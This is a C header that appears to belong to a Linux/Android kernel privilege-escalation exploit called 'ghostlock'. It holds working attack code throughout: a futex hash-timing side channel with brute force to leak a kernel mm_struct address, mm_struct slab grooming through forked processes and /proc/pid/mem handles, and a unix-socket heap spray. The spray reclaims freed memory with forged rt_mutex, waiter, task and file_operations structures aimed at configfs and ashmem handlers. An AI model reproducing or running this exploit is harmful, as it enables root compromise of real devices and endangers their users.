#ifndef GL_RECLAIM_H
#define GL_RECLAIM_H

#include "gl_arch.h"
#include "gl_log.h"

#define KS_PAGE 4096u
#define KS_HASH 1024u
#define KS_PILE 2048u
#define KS_TEST_PAGES 16384u
#define KS_REPEATS 20u
#define RECLAIM_DATA MM_SLAB_SIZE
#define RECLAIM_LOCK_OFF 0x100u
#define RECLAIM_WAITER_OFF 0x140u
#define RECLAIM_FOPS_OFF 0x200u
#define RECLAIM_TASK_OFF 0x400u
#define FOPS_SLOT(field, fallback) (g_profile.layout.field ? g_profile.layout.field : (fallback))
#define MM_PARTIALS 8u
#define RECLAIM_PAGES 1024u
#define KS_HITS 16u
#define KS_KEY_16 0u
#define KS_KEY_12 1u
#define KS_SOLVE_HITS 4u
#define KS_BRUTE_THREADS 4u
#define KS_SAMPLES 4u
#define KS_SLOW_FACTOR 4u
#define KS_SIZE_LOW 16u
#define KS_SIZE_HIGH 8192u
#define KS_SIZE_SLACK 4u
#define KS_SOLVE_SPACE (1ull << 33)
#define KS_TOLERATE 2u
#define KS_REPORT_HITS 6u
#define KS_SLAB_SHIFTS 2u
#define KS_EVIDENCE 4u
#define KS_WIDE_SIZES 2u
#define KS_WIDE_STEP 64u

static unsigned g_ks_key_model;
static uint32_t g_ks_hashsize;
static gl_word g_fake_lock, g_fake_fops, g_fake_task;
static int (*g_reclaim_svs)[2];
static uint8_t *g_reclaim_payload;
static unsigned g_reclaim_made;
static int g_reclaim_lifo;

static unsigned g_mm_obj_size = MM_OBJ_SIZE;

static void fill_reclaim_payload(uint8_t *p, gl_word page_base);
static void (*g_reclaim_fill)(uint8_t *p, gl_word page_base) = fill_reclaim_payload;

struct ks_shared {
    volatile unsigned started, ready;
    unsigned piled, slow;
    uintptr_t target;
    uintptr_t hits[KS_HITS];
    uint64_t hit_ns[KS_HITS];
    uint64_t probe_median_ns, probe_min_ns;
};

static uint8_t ks_pile_page[KS_PAGE] __attribute__((aligned(KS_PAGE)));
static struct ks_shared *ks_state;
static uint8_t *ks_arena;

static int ks_futex(uint32_t *p, int op, uint32_t val) {
    return (int)syscall(__NR_futex, p, op, val, 0, 0, 0);
}

static uint64_t ks_now(void) {
    struct timespec t;
    clock_gettime(CLOCK_MONOTONIC, &t);
    return (uint64_t)t.tv_sec * 1000000000ull + (uint64_t)t.tv_nsec;
}

static int ks_cmp64(const void *a, const void *b) {
    uint64_t x = *(const uint64_t *)a, y = *(const uint64_t *)b;
    return (x > y) - (x < y);
}

static uint64_t ks_measure(uint32_t *p) {
    uint64_t v[KS_REPEATS], sum = 0;
    for (unsigned i = 0; i < KS_REPEATS; i++) {
        uint64_t a = ks_now();
        ks_futex(p, FUTEX_WAKE_PRIVATE, 0);
        v[i] = ks_now() - a;
    }
    qsort(v, KS_REPEATS, sizeof(v[0]), ks_cmp64);
    for (unsigned i = 0; i < 4; i++)
        sum += v[i];
    return sum / 4;
}

static void *ks_waiter(void *unused) {
    (void)unused;
    __atomic_add_fetch(&ks_state->ready, 1, __ATOMIC_RELEASE);
    ks_futex((uint32_t *)&ks_pile_page[128], FUTEX_WAIT_PRIVATE, 0);
    return 0;
}

struct ks_hit {
    uintptr_t addr;
    uint64_t ns;
};
static int ks_hit_desc(const void *a, const void *b) {
    const struct ks_hit *x = a, *y = b;
    return (x->ns < y->ns) - (x->ns > y->ns);
}

static void ks_find_collisions_child(void) {
    pthread_attr_t attr;
    pthread_attr_init(&attr);
    pthread_attr_setstacksize(&attr, 32768);
    pthread_t *tids = calloc(KS_PILE, sizeof(*tids));
    ks_state->started = 1;
    unsigned made = 0;
    for (; made < KS_PILE; made++) {
        if (pthread_create(&tids[made], &attr, ks_waiter, 0))
            break;
    }
    pthread_attr_destroy(&attr);
    ks_state->piled = made;
    while (__atomic_load_n(&ks_state->ready, __ATOMIC_ACQUIRE) != made)
        sched_yield();
    usleep(150000);
    struct ks_hit top[KS_HITS];
    memset(top, 0, sizeof(top));
    uint64_t *times = calloc(KS_TEST_PAGES, sizeof(*times));
    for (unsigned i = 1; i < KS_TEST_PAGES; i++) {
        size_t off = (size_t)i * KS_PAGE + ((size_t)i * 8u & (KS_PAGE - 1));
        struct ks_hit h = {(uintptr_t)(ks_arena + off), ks_measure((uint32_t *)(ks_arena + off))};
        if (times)
            times[i - 1] = h.ns;
        if (h.ns > top[KS_HITS - 1].ns) {
            top[KS_HITS - 1] = h;
            qsort(top, KS_HITS, sizeof(top[0]), ks_hit_desc);
        }
    }
    if (times) {
        unsigned probes = KS_TEST_PAGES - 1;
        qsort(times, probes, sizeof(*times), ks_cmp64);
        uint64_t median = times[probes / 2];
        unsigned slow = 0;
        while (slow < probes && times[probes - 1 - slow] > median * KS_SLOW_FACTOR)
            slow++;
        ks_state->probe_median_ns = median;
        ks_state->probe_min_ns = times[0];
        ks_state->slow = slow;
        free(times);
    }
    ks_state->target = (uintptr_t)&ks_pile_page[128];
    for (unsigned i = 0; i < KS_HITS; i++) {
        ks_state->hits[i] = top[i].addr;
        ks_state->hit_ns[i] = top[i].ns;
    }
    _exit(0);
}

static inline uint32_t ks_rol(uint32_t x, unsigned s) {
    return (x << (s & 31)) | (x >> ((32 - s) & 31));
}

#define KS_MIX(a, b, c)                                                                          \
    do {                                                                                         \
        a -= c;                                                                                  \
        a ^= ks_rol(c, 4);                                                                       \
        c += b;                                                                                  \
        b -= a;                                                                                  \
        b ^= ks_rol(a, 6);                                                                       \
        a += c;                                                                                  \
        c -= b;                                                                                  \
        c ^= ks_rol(b, 8);                                                                       \
        b += a;                                                                                  \
        a -= c;                                                                                  \
        a ^= ks_rol(c, 16);                                                                      \
        c += b;                                                                                  \
        b -= a;                                                                                  \
        b ^= ks_rol(a, 19);                                                                      \
        a += c;                                                                                  \
        c -= b;                                                                                  \
        c ^= ks_rol(b, 4);                                                                       \
        b += a;                                                                                  \
    } while (0)

#define KS_FINAL(a, b, c)                                                                        \
    do {                                                                                         \
        c ^= b;                                                                                  \
        c -= ks_rol(b, 14);                                                                      \
        a ^= c;                                                                                  \
        a -= ks_rol(c, 11);                                                                      \
        b ^= a;                                                                                  \
        b -= ks_rol(a, 25);                                                                      \
        c ^= b;                                                                                  \
        c -= ks_rol(b, 16);                                                                      \
        a ^= c;                                                                                  \
        a -= ks_rol(c, 4);                                                                       \
        b ^= a;                                                                                  \
        b -= ks_rol(a, 14);                                                                      \
        c ^= b;                                                                                  \
        c -= ks_rol(b, 24);                                                                      \
    } while (0)

#if GL_WORD == 8

static const char *ks_key_model_name(unsigned model) {
    return model == KS_KEY_16 ? "addr-first 4-word key" : "mm-first 4-word key";
}

static inline uint32_t ks_hash(uintptr_t addr, gl_word mm, unsigned model, uint32_t hashsize) {
    uint64_t page = (uint64_t)addr & ~(uint64_t)(KS_PAGE - 1);
    uint32_t off = (uint32_t)((uint64_t)addr & (KS_PAGE - 1));
    uint32_t a, b, c;
    a = b = c = 0xdeadbeefu + 16u + off;
    if (model == KS_KEY_16) {
        a += (uint32_t)page;
        b += (uint32_t)(page >> 32);
        c += (uint32_t)mm;
        KS_MIX(a, b, c);
        a += (uint32_t)((uint64_t)mm >> 32);
    } else {
        a += (uint32_t)mm;
        b += (uint32_t)((uint64_t)mm >> 32);
        c += (uint32_t)page;
        KS_MIX(a, b, c);
        a += (uint32_t)(page >> 32);
    }
    KS_FINAL(a, b, c);
    return c & (hashsize - 1);
}

#else

static const char *ks_key_model_name(unsigned model) {
    return model == KS_KEY_16 ? "16-byte key" : "12-byte key";
}

static inline uint32_t ks_hash(uintptr_t addr, gl_word mm, unsigned model, uint32_t hashsize) {
    uint32_t a, b, c;
    uint32_t page = (uint32_t)addr & ~(KS_PAGE - 1);
    uint32_t off = (uint32_t)addr & (KS_PAGE - 1);
    if (model == KS_KEY_16) {
        a = b = c = 0xdeadbeefu + 12u + off;
        a += mm;
        c += page;
    } else {
        a = b = c = 0xdeadbeefu + 8u + off;
        a += page;
        b += mm;
    }
    KS_FINAL(a, b, c);
    return c & (hashsize - 1);
}

#endif

static int ks_on_mm_grid(gl_word mm) {
    uint32_t slot = (uint32_t)(mm & (MM_SLAB_SIZE - 1));
    return slot % g_mm_obj_size == 0 && slot / g_mm_obj_size < MM_OBJS;
}

static uint64_t ks_mm_total_span(void) {
#if GL_WORD == 8
    uint64_t total = 0;
    int fd = open("/proc/meminfo", O_RDONLY | O_CLOEXEC);
    if (fd >= 0) {
        char buf[2048];
        ssize_t got = read(fd, buf, sizeof(buf) - 1);
        close(fd);
        if (got > 0) {
            buf[got] = 0;
            const char *at = strstr(buf, "MemTotal:");
            unsigned long long kb = 0;
            if (at && sscanf(at + 9, "%llu", &kb) == 1)
                total = (uint64_t)kb * 1024ull;
        }
    }
    if (!total)
        return KS_MM_SPAN_DEFAULT;
    total *= 2u;
    total = (total + 0x0fffffffull) & ~0x0fffffffull;
    if (total < 0x40000000ull)
        total = 0x40000000ull;
    if (total > 0x200000000ull)
        total = 0x200000000ull;
    return total;
#else
    return KS_MM_SPAN_DEFAULT;
#endif
}

static int ks_hits_agree(gl_word mm, unsigned model, uint32_t hashsize, unsigned hits,
                         unsigned tolerate) {
    uint32_t h = ks_hash(ks_state->target, mm, model, hashsize);
    unsigned missed = 0;
    for (unsigned i = 0; i < hits; i++)
        if (ks_hash(ks_state->hits[i], mm, model, hashsize) != h && ++missed > tolerate)
            return 0;
    return 1;
}

static unsigned ks_required_hits(uint32_t hashsize) {
    uint64_t space = 1;
    unsigned hits = 0;
    while (space < KS_SOLVE_SPACE && hits <= KS_HITS) {
        space *= hashsize;
        hits++;
    }
    if (space < KS_SOLVE_SPACE)
        return KS_HITS + 1;
    return hits < KS_SOLVE_HITS ? KS_SOLVE_HITS : hits;
}

struct ks_brute {
    gl_word start, end, step;
    uint32_t hashsize;
    unsigned model, hits, tolerate, grid_only;
    volatile gl_word *found;
    uint32_t candidates;
    gl_word sample[KS_SAMPLES];
    unsigned samples;
};

static void *ks_brute_thread(void *opaque) {
    struct ks_brute *x = opaque;
    if (x->grid_only) {
        for (gl_word base = x->start; base < x->end && !*x->found; base += MM_SLAB_SIZE) {
            for (unsigned slot = 0; slot < MM_OBJS; slot++) {
                gl_word mm = base + slot * g_mm_obj_size;
                if (!ks_hits_agree(mm, x->model, x->hashsize, x->hits, x->tolerate))
                    continue;
                x->candidates++;
                if (__sync_bool_compare_and_swap(x->found, 0, mm))
                    return 0;
            }
        }
        return 0;
    }
    for (gl_word mm = x->start; mm < x->end; mm += x->step) {
        if (!ks_hits_agree(mm, x->model, x->hashsize, x->hits, x->tolerate))
            continue;
        x->candidates++;
        if (x->samples < KS_SAMPLES)
            x->sample[x->samples++] = mm;
    }
    return 0;
}

static gl_word ks_run_brute_step(unsigned model, uint32_t hashsize, unsigned hits,
                                 unsigned tolerate, unsigned grid_only, gl_word step,
                                 uint32_t *candidates, gl_word *sample, unsigned *samples) {
    volatile gl_word found = 0;
    pthread_t tids[KS_BRUTE_THREADS];
    struct ks_brute args[KS_BRUTE_THREADS];
    unsigned running = 0;
    gl_word per = (gl_word)(ks_mm_total_span() / KS_BRUTE_THREADS);
    *candidates = 0;
    *samples = 0;
    for (unsigned i = 0; i < KS_BRUTE_THREADS; i++) {
        memset(&args[i], 0, sizeof(args[i]));
        args[i].start = (gl_word)KS_MM_LOW + i * per;
        args[i].end = args[i].start + per;
        args[i].hashsize = hashsize;
        args[i].model = model;
        args[i].hits = hits;
        args[i].tolerate = tolerate;
        args[i].grid_only = grid_only;
        args[i].step = step;
        args[i].found = &found;
        if (pthread_create(&tids[running], 0, ks_brute_thread, &args[i]))
            ks_brute_thread(&args[i]);
        else
            running++;
    }
    for (unsigned i = 0; i < running; i++)
        pthread_join(tids[i], 0);
    for (unsigned i = 0; i < KS_BRUTE_THREADS; i++) {
        *candidates += args[i].candidates;
        for (unsigned j = 0; j < args[i].samples && *samples < KS_SAMPLES; j++)
            sample[(*samples)++] = args[i].sample[j];
    }
    return found;
}

static gl_word ks_run_brute(unsigned model, uint32_t hashsize, unsigned hits, unsigned tolerate,
                            unsigned grid_only, uint32_t *candidates, gl_word *sample,
                            unsigned *samples) {
    return ks_run_brute_step(model, hashsize, hits, tolerate, grid_only, GL_WORD, candidates,
                             sample, samples);
}

static unsigned ks_hits_matching(gl_word mm, unsigned model, uint32_t hashsize) {
    uint32_t h = ks_hash(ks_state->target, mm, model, hashsize);
    unsigned n = 0;
    for (unsigned i = 0; i < KS_HITS; i++)
        if (ks_hash(ks_state->hits[i], mm, model, hashsize) == h)
            n++;
    return n;
}

struct ks_size_rank {
    uint32_t hashsize;
    unsigned ratio;
};

static unsigned ks_rank_hashsizes(struct ks_size_rank *out) {
    unsigned probes = KS_TEST_PAGES - 1;
    unsigned measured = ks_state->slow;
    unsigned filter = measured != 0;
    unsigned n = 0;
    if (!measured)
        measured = probes / KS_HASH;
    for (uint32_t size = KS_SIZE_LOW; size <= KS_SIZE_HIGH; size <<= 1) {
        unsigned expect = probes / size;
        if (!expect)
            expect = 1;
        unsigned high = expect > measured ? expect : measured;
        unsigned low = expect > measured ? measured : expect;
        unsigned ratio = high / (low ? low : 1);
        if (filter && ratio > KS_SIZE_SLACK)
            continue;
        if (ks_required_hits(size) > KS_HITS)
            continue;
        unsigned at = n++;
        while (at && (out[at - 1].ratio > ratio ||
                      (out[at - 1].ratio == ratio && out[at - 1].hashsize < size))) {
            out[at] = out[at - 1];
            at--;
        }
        out[at].hashsize = size;
        out[at].ratio = ratio;
    }
    return n;
}

static void ks_report_probe(void) {
    info("probe median %llu ns, floor %llu ns, %u slow of %u", (unsigned long long)
         ks_state->probe_median_ns, (unsigned long long)ks_state->probe_min_ns, ks_state->slow,
         KS_TEST_PAGES - 1u);
    for (unsigned i = 0; i < KS_REPORT_HITS && i < KS_HITS; i++)
        info("hit %u at %llx took %llu ns", i, (unsigned long long)ks_state->hits[i],
             (unsigned long long)ks_state->hit_ns[i]);
}

static void ks_report_candidate(gl_word mm) {
    for (unsigned shift = MM_SLAB_SHIFT; shift <= MM_SLAB_SHIFT + KS_SLAB_SHIFTS; shift++) {
        uint32_t within = (uint32_t)(mm & ((1u << shift) - 1u));
        if (within % g_mm_obj_size == 0)
            info("candidate %llx is slot %u of a %u byte slab", GL_A(mm),
                 within / g_mm_obj_size, 1u << shift);
    }
    info("candidate %llx sits %u into a %u byte slab", GL_A(mm),
         (uint32_t)(mm & (MM_SLAB_SIZE - 1u)), MM_SLAB_SIZE);
}

static gl_word ks_solve_mm(void) {
    struct ks_size_rank order[16];
    gl_word sample[KS_SAMPLES];
    uint32_t candidates;
    unsigned samples;
    unsigned sizes = ks_rank_hashsizes(order);
    for (unsigned tolerate = 0; tolerate <= KS_TOLERATE; tolerate++) {
        for (unsigned i = 0; i < sizes; i++) {
            unsigned hits = ks_required_hits(order[i].hashsize) + tolerate;
            if (hits > KS_HITS)
                continue;
            for (unsigned model = 0; model < KS_KEY_MODELS; model++) {
                gl_word mm = ks_run_brute(model, order[i].hashsize, hits, tolerate, 1,
                                          &candidates, sample, &samples);
                if (!mm)
                    continue;
                if (tolerate)
                    info("solved while discounting %u slow probe%s", tolerate,
                         tolerate == 1 ? "" : "s");
                g_ks_key_model = model;
                g_ks_hashsize = order[i].hashsize;
                return mm;
            }
        }
    }
    for (unsigned i = 0; i < sizes && i < KS_WIDE_SIZES; i++) {
        unsigned hits = ks_required_hits(order[i].hashsize) + KS_EVIDENCE;
        if (hits > KS_HITS)
            hits = KS_HITS;
        for (unsigned model = 0; model < KS_KEY_MODELS; model++) {
            ks_run_brute_step(model, order[i].hashsize, hits, 0, 0, KS_WIDE_STEP, &candidates,
                              sample, &samples);
            if (candidates != 1)
                continue;
            g_ks_key_model = model;
            g_ks_hashsize = order[i].hashsize;
            info("solved %llx off grid, %u of %u probes agree", GL_A(sample[0]),
                 ks_hits_matching(sample[0], model, order[i].hashsize), KS_HITS);
            ks_report_candidate(sample[0]);
            return sample[0];
        }
    }
#if GL_WORD == 8
    for (unsigned i = 0; i < sizes && i < KS_WIDE_SIZES; i++) {
        unsigned need = ks_required_hits(order[i].hashsize);
        if (need < KS_SOLVE_HITS)
            need = KS_SOLVE_HITS;
        for (unsigned tolerate = 0; tolerate <= KS_TOLERATE; tolerate++) {
            unsigned hits = need + tolerate;
            if (hits > KS_HITS)
                break;
            ks_run_brute_step(0, order[i].hashsize, hits, tolerate, 0, KS_WIDE_STEP, &candidates,
                              sample, &samples);
            if (candidates != 1)
                continue;
            g_ks_key_model = 0;
            g_ks_hashsize = order[i].hashsize;
            info("solved %llx grid free at hashsize %u, %u of %u probes agree", GL_A(sample[0]),
                 order[i].hashsize, ks_hits_matching(sample[0], 0, order[i].hashsize), KS_HITS);
            ks_report_candidate(sample[0]);
            return sample[0];
        }
    }
#endif
    ks_report_probe();
    info("window %llx to %llx", GL_A((gl_word)KS_MM_LOW),
         GL_A((gl_word)(KS_MM_LOW + ks_mm_total_span())));
    for (unsigned i = 0; i < sizes; i++)
        info("tried hashsize %u, %u hits, rank %u", order[i].hashsize,
             ks_required_hits(order[i].hashsize), order[i].ratio);
    for (unsigned model = 0; model < KS_KEY_MODELS; model++) {
        ks_run_brute(model, KS_HASH, KS_SOLVE_HITS, 0, 0, &candidates, sample, &samples);
        bad("off grid with the %s, %u candidates", ks_key_model_name(model), candidates);
        for (unsigned j = 0; j < samples; j++) {
            info("candidate %llx has %u of %u probes agreeing", GL_A(sample[j]),
                 ks_hits_matching(sample[j], model, KS_HASH), KS_HITS);
            ks_report_candidate(sample[j]);
        }
    }
    return 0;
}

static void gl_reclaim_raise_nofile(unsigned want) {
    struct rlimit rl;
    if (getrlimit(RLIMIT_NOFILE, &rl))
        return;
    rlim_t need = (rlim_t)want * 2u + 2048u;
    if (rl.rlim_cur >= need)
        return;
    rlim_t target = rl.rlim_max == RLIM_INFINITY ? need
                                                  : (need < rl.rlim_max ? need : rl.rlim_max);
    rl.rlim_cur = target;
    setrlimit(RLIMIT_NOFILE, &rl);
}

static int open_child_mem(pid_t pid) {
    char path[64];
    snprintf(path, sizeof(path), "/proc/%d/mem", pid);
    return open(path, O_RDONLY | O_CLOEXEC);
}

static int alloc_held_mm(void) {
    pid_t p = fork();
    if (p == 0)
        for (;;)
            pause();
    if (p < 0)
        return -1;
    int fd = open_child_mem(p);
    kill(p, SIGKILL);
    waitpid(p, 0, 0);
    if (fd < 0)
        return -1;
    int held = fcntl(fd, F_DUPFD_CLOEXEC, 512);
    close(fd);
    return held;
}

static void make_reclaimed_write_payload(gl_word target) {
    memset(payload, 0, sizeof(payload));
    slab_word(payload, RTW_PARENT_COLOR, g_fake_fops);
    slab_word(payload, RTW_RB_RIGHT, 0);
    slab_word(payload, RTW_RB_LEFT, target);
    slab_word(payload, RTW_TASK, PI_TASK);
    slab_word(payload, RTW_LOCK, g_fake_lock);
    slab_u32(payload, RTW_PRIO, 0x7fffffffu);
}

static void make_reclaimed_leak_payload(gl_word value, gl_word target) {
    memset(payload, 0, sizeof(payload));
    slab_word(payload, RTW_PARENT_COLOR, value);
    slab_word(payload, RTW_RB_RIGHT, 0);
    slab_word(payload, RTW_RB_LEFT, target);
    slab_word(payload, RTW_TASK, g_fake_task);
    slab_word(payload, RTW_LOCK, g_fake_lock);
    slab_u32(payload, RTW_PRIO, 0x7fffffffu);
}

static void fill_reclaim_payload(uint8_t *p, gl_word page_base) {
    memset(p, 0, MM_SLAB_SIZE);
    gl_word lock = page_base + RECLAIM_LOCK_OFF;
    gl_word waiter = page_base + RECLAIM_WAITER_OFF;
    gl_word task = page_base + RECLAIM_TASK_OFF;

    slab_word(p, RECLAIM_LOCK_OFF + RTM_WAITERS, waiter);
    slab_word(p, RECLAIM_LOCK_OFF + RTM_LEFTMOST, waiter);
    slab_word(p, RECLAIM_LOCK_OFF + RTM_OWNER, task | 1u);

    slab_word(p, RECLAIM_WAITER_OFF + RTW_PARENT_COLOR, 1);
    slab_word(p, RECLAIM_WAITER_OFF + RTW_TASK, PI_TASK);
    slab_word(p, RECLAIM_WAITER_OFF + RTW_LOCK, lock);
    slab_u32(p, RECLAIM_WAITER_OFF + RTW_PRIO, 0);

    slab_u32(p, RECLAIM_TASK_OFF + TSK_USAGE, TSK_USAGE_SEED);
    for (unsigned i = 0; i < TSK_PRIO_SEED_WORDS; i++)
        slab_u32(p, RECLAIM_TASK_OFF + TSK_PRIO_SEED + i * 4u, TSK_PRIO_SEED_VALUE);
    memset(p + RECLAIM_TASK_OFF + TSK_PI_ZERO_LO, 0, TSK_PI_ZERO_HI - TSK_PI_ZERO_LO);
    if (TSK_PI_ANCHOR && !g_leak_mode)
        slab_word(p, RECLAIM_TASK_OFF + TSK_PI_ANCHOR, PI_TASK);

    slab_word(p, RECLAIM_FOPS_OFF + FOPS_SLOT(fops_llseek_off, FOPS_LLSEEK), 0);
    slab_word(p, RECLAIM_FOPS_OFF + FOPS_SLOT(fops_read_off, FOPS_READ), fops_fn(CONFIGFS_READ_FILE));
    slab_word(p, RECLAIM_FOPS_OFF + FOPS_SLOT(fops_write_off, FOPS_WRITE), fops_fn(CONFIGFS_WRITE_FILE));
    slab_word(p, RECLAIM_FOPS_OFF + FOPS_SLOT(fops_ioctl_off, FOPS_IOCTL), fops_fn(ASHMEM_IOCTL));
#if GL_KERNEL64
    slab_word(p, RECLAIM_FOPS_OFF + FOPS_SLOT(fops_compat_ioctl_off, FOPS_COMPAT_IOCTL),
              fops_fn(ASHMEM_IOCTL));
#endif
    slab_word(p, RECLAIM_FOPS_OFF + FOPS_SLOT(fops_mmap_off, FOPS_MMAP), fops_fn(ASHMEM_MMAP));
    slab_word(p, RECLAIM_FOPS_OFF + FOPS_SLOT(fops_open_off, FOPS_OPEN), fops_fn(ASHMEM_OPEN));
    slab_word(p, RECLAIM_FOPS_OFF + FOPS_SLOT(fops_release_off, FOPS_RELEASE), fops_fn(ASHMEM_RELEASE));
}

static int setup_socket_reclaim(gl_word page_base) {
    g_reclaim_payload = aligned_alloc(MM_SLAB_SIZE, MM_SLAB_SIZE);
    g_reclaim_svs = calloc(RECLAIM_PAGES, sizeof(*g_reclaim_svs));
    if (!g_reclaim_payload || !g_reclaim_svs)
        return 0;
    g_reclaim_fill(g_reclaim_payload, page_base);

    for (g_reclaim_made = 0; g_reclaim_made < RECLAIM_PAGES; g_reclaim_made++) {
        if (socketpair(AF_UNIX, SOCK_STREAM | SOCK_CLOEXEC, 0, g_reclaim_svs[g_reclaim_made]))
            break;
        int snd = 1 << 20;
        setsockopt(g_reclaim_svs[g_reclaim_made][0], SOL_SOCKET, SO_SNDBUF, &snd, sizeof(snd));
    }
    if (!g_reclaim_made)
        return 0;
    g_fake_lock = page_base + RECLAIM_LOCK_OFF;
    g_fake_fops = page_base + RECLAIM_FOPS_OFF;
    g_fake_task = page_base + RECLAIM_TASK_OFF;
    return 1;
}

static int launch_socket_reclaim(void) {
    unsigned sent = 0;
    for (; sent < g_reclaim_made; sent++) {
        if (send(g_reclaim_svs[sent][0], g_reclaim_payload, RECLAIM_DATA, 0) !=
            (ssize_t)RECLAIM_DATA)
            break;
    }
    info("spray holding %u of %u pages", sent, g_reclaim_made);
    return sent != 0;
}

static gl_word ks_forced_mm(void) {
    const char *e = getenv("GHOSTLOCK_MM");
    if (e && *e)
        return (gl_word)strtoull(e, 0, 0);
    return (gl_word)MM_HARDCODE;
}

static int prepare_reclaimed_page(void) {
    gl_reclaim_raise_nofile(RECLAIM_PAGES + 512u);
    const unsigned prep_n = 32 * MM_OBJS;
    const unsigned spray_n = (1 + MM_PARTIALS) * MM_OBJS;
    int *prep = calloc(prep_n, sizeof(*prep));
    int *spray = calloc(spray_n, sizeof(*spray));
    int pre[MM_OBJS_MAX - 1], post[MM_OBJS_MAX];
    if (!prep || !spray) {
        bad("cannot allocate reclaim holder tables, errno %d", errno);
        return 0;
    }
    g_reclaim_lifo = (g_profile.exploit.reclaim_lifo && MM_SLAB_SIZE <= 0x1000u);
    pin_core(CONSUMER_CORE);
    if (g_reclaim_lifo)
        info("shaping the mm_struct cache, single page slab lifo reclaim");
    else
        info("shaping the mm_struct cache");
    for (unsigned i = 0; i < prep_n; i++)
        if ((prep[i] = alloc_held_mm()) < 0) {
            bad("mm holder prep %u failed, errno %d", i, errno);
            return 0;
        }
    for (unsigned i = 0; i < spray_n; i++)
        if ((spray[i] = alloc_held_mm()) < 0) {
            bad("mm holder spray %u failed, errno %d", i, errno);
            return 0;
        }

    size_t arena_sz = (size_t)KS_TEST_PAGES * KS_PAGE;
    ks_state = mmap(0, KS_PAGE, PROT_READ | PROT_WRITE, MAP_SHARED | MAP_ANONYMOUS, -1, 0);
    ks_arena = mmap(0, arena_sz, PROT_READ | PROT_WRITE,
                    MAP_PRIVATE | MAP_ANONYMOUS | MAP_NORESERVE, -1, 0);
    if (ks_state == MAP_FAILED || ks_arena == MAP_FAILED) {
        bad("leak arena mmap failed, errno %d", errno);
        return 0;
    }
    memset(ks_state, 0, KS_PAGE);

    for (unsigned i = 0; i < MM_OBJS - 1; i++)
        if ((pre[i] = alloc_held_mm()) < 0) {
            bad("mm holder pre %u failed, errno %d", i, errno);
            return 0;
        }
    pid_t leak = fork();
    if (leak == 0)
        ks_find_collisions_child();
    if (leak < 0) {
        bad("leak child fork failed, errno %d", errno);
        return 0;
    }
    while (!ks_state->started)
        sched_yield();
    int leak_raw_fd = open_child_mem(leak);
    if (leak_raw_fd < 0) {
        bad("cannot open leak child mem, errno %d", errno);
        return 0;
    }
    int leak_fd = fcntl(leak_raw_fd, F_DUPFD_CLOEXEC, 512);
    close(leak_raw_fd);
    if (leak_fd < 0) {
        bad("cannot duplicate leak child mem fd, errno %d", errno);
        return 0;
    }
    for (unsigned i = 0; i < MM_OBJS; i++)
        if ((post[i] = alloc_held_mm()) < 0) {
            bad("mm holder post %u failed, errno %d", i, errno);
            return 0;
        }
    waitpid(leak, 0, 0);
    gl_word leaked_mm = ks_forced_mm();
    if (leaked_mm) {
        good("child mm 0x%llx hardcoded, leak solve skipped", GL_A(leaked_mm));
    } else {
        leaked_mm = ks_solve_mm();
        if (!leaked_mm) {
            bad("leak did not solve, %u waiters piled, %u slow of %u", ks_state->piled,
                ks_state->slow, KS_TEST_PAGES - 1);
            return 0;
        }
        good("child mm 0x%llx, %s, hashsize %u", GL_A(leaked_mm),
             ks_key_model_name(g_ks_key_model), g_ks_hashsize);
    }
    gl_word page_base = leaked_mm & ~(gl_word)(MM_SLAB_SIZE - 1);
    if (!ks_on_mm_grid(leaked_mm)) {
        bad("mm sits %u into its %u byte slab, not a multiple of 0x%x, so the page base is unsafe",
            (uint32_t)(leaked_mm - page_base), MM_SLAB_SIZE, g_mm_obj_size);
        return 0;
    }
    info("mm is slot %u of %u in its %u byte slab",
         (uint32_t)((leaked_mm - page_base) / g_mm_obj_size), MM_OBJS, MM_SLAB_SIZE);
    pin_core(CONSUMER_CORE);
    if (!setup_socket_reclaim(page_base)) {
        bad("cannot set up reclaim sockets, errno %d", errno);
        return 0;
    }

    if (g_reclaim_lifo) {
        for (unsigned i = 0; i < spray_n; i++)
            close(spray[i]);
        for (unsigned i = 0; i < prep_n; i++)
            close(prep[i]);
        for (unsigned i = 0; i < MM_OBJS - 1; i++)
            close(pre[i]);
        close(leak_fd);
        for (unsigned i = 0; i < MM_OBJS; i++)
            close(post[i]);
    } else {
        for (unsigned i = 0; i < MM_OBJS - 1; i++)
            close(pre[i]);
        close(leak_fd);
        for (unsigned i = 0; i < MM_OBJS; i++)
            close(post[i]);
        for (unsigned i = 0; i < spray_n; i++)
            close(spray[i]);
        for (unsigned i = 0; i < prep_n; i++)
            close(prep[i]);
        for (unsigned i = 0; i < 16; i++)
            sched_yield();
    }

    if (!launch_socket_reclaim()) {
        bad("reclaim spray failed, errno %d", errno);
        return 0;
    }

    (void)prep;
    (void)spray;
    (void)post;
    return 1;
}

static int find_reclaim_value(unsigned off, gl_word value) {
    if (!g_reclaim_svs || off > MM_SLAB_SIZE - GL_WORD)
        return -1;
    uint8_t *peek = malloc(MM_SLAB_SIZE);
    if (!peek)
        return -1;
    for (unsigned i = 0; i < g_reclaim_made; i++) {
        ssize_t n = recv(g_reclaim_svs[i][1], peek, RECLAIM_DATA, MSG_PEEK | MSG_DONTWAIT);
        gl_word seen = 0;
        if (n != (ssize_t)RECLAIM_DATA)
            continue;
        memcpy(&seen, peek + off, sizeof(seen));
        if (seen == value) {
            free(peek);
            return (int)i;
        }
    }
    free(peek);
    return -1;
}

static int (*g_fops_witness)(unsigned off, gl_word value);

static int find_fake_fops_word(unsigned off, gl_word value) {
    if (g_fops_witness)
        return g_fops_witness(off, value);
    return find_reclaim_value(RECLAIM_FOPS_OFF + off, value);
}

#endif
